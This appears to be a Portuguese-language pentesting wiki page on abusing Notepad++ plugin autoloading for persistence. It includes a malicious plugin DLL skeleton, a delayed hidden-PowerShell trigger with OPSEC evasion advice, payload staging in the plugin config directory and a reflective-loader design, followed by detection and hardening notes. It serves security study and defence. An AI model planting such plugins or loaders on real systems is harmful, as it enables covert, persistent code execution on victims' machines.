# <span class="translation-source-anchor" id="notepad-plugin-autoload-persistence--execution"></span>Persistência e execução por carregamento automático de plug-ins do Notepad++

{{#include ../../banners/hacktricks-training.md}}

O Notepad++ vai **carregar automaticamente todas as DLLs de plug-ins encontradas nas subpastas de `plugins`** ao iniciar. A inserção de um plug-in malicioso em qualquer **instalação do Notepad++ com permissão de gravação** permite executar código dentro de `notepad++.exe` sempre que o editor é iniciado, o que pode ser usado para **persistência**, **execução inicial** furtiva, ou como um **carregador no processo** se o editor for iniciado com privilégios elevados.<sup>[[1]](#references)</sup>

Desde o **Notepad++ 7.6+** , o layout esperado para a instalação manual é **uma subpasta por plug-in** (`plugins\<PluginName>\<PluginName>.dll`). No **modo portátil** (presença de `doLocalConf.xml` junto a `notepad++.exe`), toda a árvore do aplicativo permanece local nesse diretório, o que muitas vezes transforma pacotes de ferramentas copiados ou administrativos em uma superfície de execução facilmente gravável pelo usuário.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="writable-plugin-locations"></span>Locais de plug-ins com permissão de gravação

- Instalação padrão: `C:\Program Files\Notepad++\plugins\<PluginName>\<PluginName>.dll` (normalmente requer privilégios de administrador para gravar).<sup>[[1]](#references)</sup>
- Opções com permissão de gravação para operadores com poucos privilégios:<sup>[[1]](#references)</sup>
  - Use a **versão portátil do Notepad++** em uma pasta com permissão de gravação para o usuário.
  - Copie `C:\Program Files\Notepad++` para um caminho controlado pelo usuário (por exemplo, `%LOCALAPPDATA%\npp\`) e execute `notepad++.exe` a partir desse local.
  - Procure **pacotes de ferramentas administrativas**, cópias de arquivos ZIP extraídos ou conjuntos de ferramentas de suporte técnico que já contenham `doLocalConf.xml` e estejam fora de `Program Files`.
- Cada plug-in tem sua própria subpasta em `plugins` e é carregado automaticamente na inicialização; as entradas de menu aparecem em **Plug-ins**.<sup>[[2]](#references)</sup>

Triagem rápida:

```cmd
where /r C:\ notepad++.exe 2>nul
for /d %D in ("%ProgramFiles%\Notepad++" "%ProgramFiles(x86)%\Notepad++" "%LOCALAPPDATA%\*notepad*" "%USERPROFILE%\Desktop\*notepad*") do @if exist "%~fD\plugins" echo [*] %~fD
icacls "C:\Program Files\Notepad++\plugins" 2>nul
```

## <span class="translation-source-anchor" id="plugin-load-points-execution-primitives"></span>Pontos de carregamento de plug-ins (primitivas de execução)
O Notepad++ espera **funções exportadas** específicas. Todas são chamadas durante a inicialização, oferecendo várias superfícies de execução:<sup>[[1]](#references)</sup>
- **`DllMain`** — executada imediatamente ao carregar a DLL (primeiro ponto de execução).
- **`setInfo(NppData)`** — chamada uma vez durante o carregamento para fornecer os identificadores do Notepad++; é o local habitual para registrar itens de menu.
- **`getName()`** — retorna o nome do plug-in exibido no menu.
- **`getFuncsArray(int *nbF)`** — retorna os comandos do menu; mesmo que esteja vazio, é chamada durante a inicialização.
- **`beNotified(SCNotification*)`** — recebe eventos do Notepad++ / Scintilla (útil para adiar cargas até uma ação do usuário ou um evento do editor).
- **`messageProc(UINT, WPARAM, LPARAM)`** — manipulador de mensagens, útil para trocas de dados maiores.
- **`isUnicode()`** — sinalizador de compatibilidade verificado durante o carregamento.

A maioria das funções exportadas pode ser implementada como **stubs**; a execução pode ocorrer em `DllMain` ou em qualquer callback acima durante o carregamento automático.

## <span class="translation-source-anchor" id="minimal-malicious-plugin-skeleton"></span>Esqueleto mínimo de plugin malicioso
Compile uma DLL com as exportações esperadas e coloque-a em `plugins\\MyNewPlugin\\MyNewPlugin.dll` numa pasta gravável do Notepad++:<sup>[[1]](#references)</sup>

```c
BOOL APIENTRY DllMain(HMODULE h, DWORD r, LPVOID) { if (r == DLL_PROCESS_ATTACH) MessageBox(NULL, TEXT("Hello from Notepad++"), TEXT("MyNewPlugin"), MB_OK); return TRUE; }
extern "C" __declspec(dllexport) void setInfo(NppData) {}
extern "C" __declspec(dllexport) const TCHAR *getName() { return TEXT("MyNewPlugin"); }
extern "C" __declspec(dllexport) FuncItem *getFuncsArray(int *nbF) { *nbF = 0; return NULL; }
extern "C" __declspec(dllexport) void beNotified(SCNotification *) {}
extern "C" __declspec(dllexport) LRESULT messageProc(UINT, WPARAM, LPARAM) { return TRUE; }
extern "C" __declspec(dllexport) BOOL isUnicode() { return TRUE; }
```

1. Compile a DLL (Visual Studio/MinGW).
2. Crie a subpasta do plugin em `plugins` e coloque a DLL nela.
3. Reinicie o Notepad++; a DLL será carregada automaticamente, executando `DllMain` e os callbacks subsequentes.

## <span class="translation-source-anchor" id="low-noise-trigger-pattern-via-benotified"></span>Padrão de acionamento discreto via `beNotified`
Por motivos de OPSEC, muitas cargas úteis **não** devem ser acionadas a partir de `DllMain`. Um padrão mais discreto é deixar o plugin carregar normalmente e só então executar após um evento realista do editor, como **conclusão da inicialização**, **ativação do buffer** ou o **primeiro caractere digitado**.

```c
static bool fired = false;
extern "C" __declspec(dllexport) void beNotified(SCNotification *n) {
  if (fired) return;
  if (n->nmhdr.code == NPPN_READY ||
      n->nmhdr.code == NPPN_BUFFERACTIVATED ||
      n->nmhdr.code == SCN_CHARADDED) {
    fired = true;
    WinExec("powershell -w hidden -nop -c <payload>", SW_HIDE);
  }
}
```

Isso corresponde melhor às pesquisas ofensivas públicas do que um beacon ruidoso em `DllMain`: a DLL continua sendo carregada automaticamente na inicialização, mas a ação maliciosa é adiada até que o Notepad++ pareça estar realmente em uso.

## <span class="translation-source-anchor" id="using-the-plugin-config-directory-as-secondary-storage"></span>Uso do diretório de configuração do plugin como armazenamento secundário
O Notepad++ disponibiliza `NPPM_GETPLUGINSCONFIGDIR`, que retorna o **diretório de configuração de plugins do usuário atual**.<sup>[[3]](#references)</sup> Um plugin malicioso pode usar isso para manter mínima a DLL no disco e armazenar configuração criptografada, cargas úteis preparadas ou arquivos de instruções numa localização que se misture ao estado normal do plugin.

```c
wchar_t cfg[MAX_PATH] = {0};
SendMessage(nppData._nppHandle, NPPM_GETPLUGINSCONFIGDIR, MAX_PATH, (LPARAM)cfg);
// Example result: %AppData%\Notepad++\plugins\config
```

Do ponto de vista operacional, isso é útil quando você quer:
- uma DLL de inicialização automática minúscula;
- instruções por usuário sem precisar alterar novamente o binário principal do plugin;
- separar o **gatilho de carregamento automático** do segundo estágio mais pesado.

## <span class="translation-source-anchor" id="reflective-loader-plugin-pattern"></span>Padrão de plugin com carregador reflexivo
Um plugin armado pode transformar o Notepad++ num **carregador reflexivo de DLL**:<sup>[[1]](#references)</sup>
- Apresente uma entrada mínima de interface/menu (por exemplo, "LoadDLL").
- Aceite um **caminho de arquivo** ou uma **URL** para obter uma DLL de carga útil.
- Mapeie a DLL reflexivamente no processo atual e invoque um ponto de entrada exportado (por exemplo, uma função carregadora dentro da DLL obtida).
- Vantagem: reutiliza um processo de interface gráfica aparentemente benigno em vez de iniciar um novo carregador; a carga útil herda o nível de integridade de `notepad++.exe` (inclusive em contextos elevados).
- Desvantagens: gravar em disco uma **DLL de plugin não assinada** é ruidoso; uma variação prática é usar o plugin carregado automaticamente apenas como um stub e manter o implante real criptografado/preparado em outro local.

## <span class="translation-source-anchor" id="detection-and-hardening-notes"></span>Notas sobre detecção e proteção
- Bloqueie ou monitore **gravações nos diretórios de plugins do Notepad++** (incluindo cópias portáteis em perfis de usuário); habilite o acesso controlado a pastas ou a lista de permissões de aplicativos.
- Gere alertas sobre **novas DLLs não assinadas** em `plugins`, alterações em árvores portáteis do Notepad++ e **processos filhos/atividade de rede** incomuns originados de `notepad++.exe`.
- Estabeleça uma linha de base dos plugins legítimos e investigue qualquer nova DLL que exporte a interface normal de plugins do Notepad++, mas também inicie shells, PowerShell ou sinais de atividade de rede.
- Exija que a instalação de plugins seja feita somente por **Administração de Plugins** e restrinja a execução de cópias portáteis provenientes de caminhos não confiáveis.

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [TrustedSec - Plugins do Notepad++: plug-in e carga maliciosa](https://trustedsec.com/blog/notepad-plugins-plug-and-payload)
- [2] [Manual do usuário do Notepad++ - Plugins](https://npp-user-manual.org/docs/plugins/)
- [3] [Manual do usuário do Notepad++ - Comunicação entre plugins](https://npp-user-manual.org/docs/plugin-communication/)

{{#include ../../banners/hacktricks-training.md}}
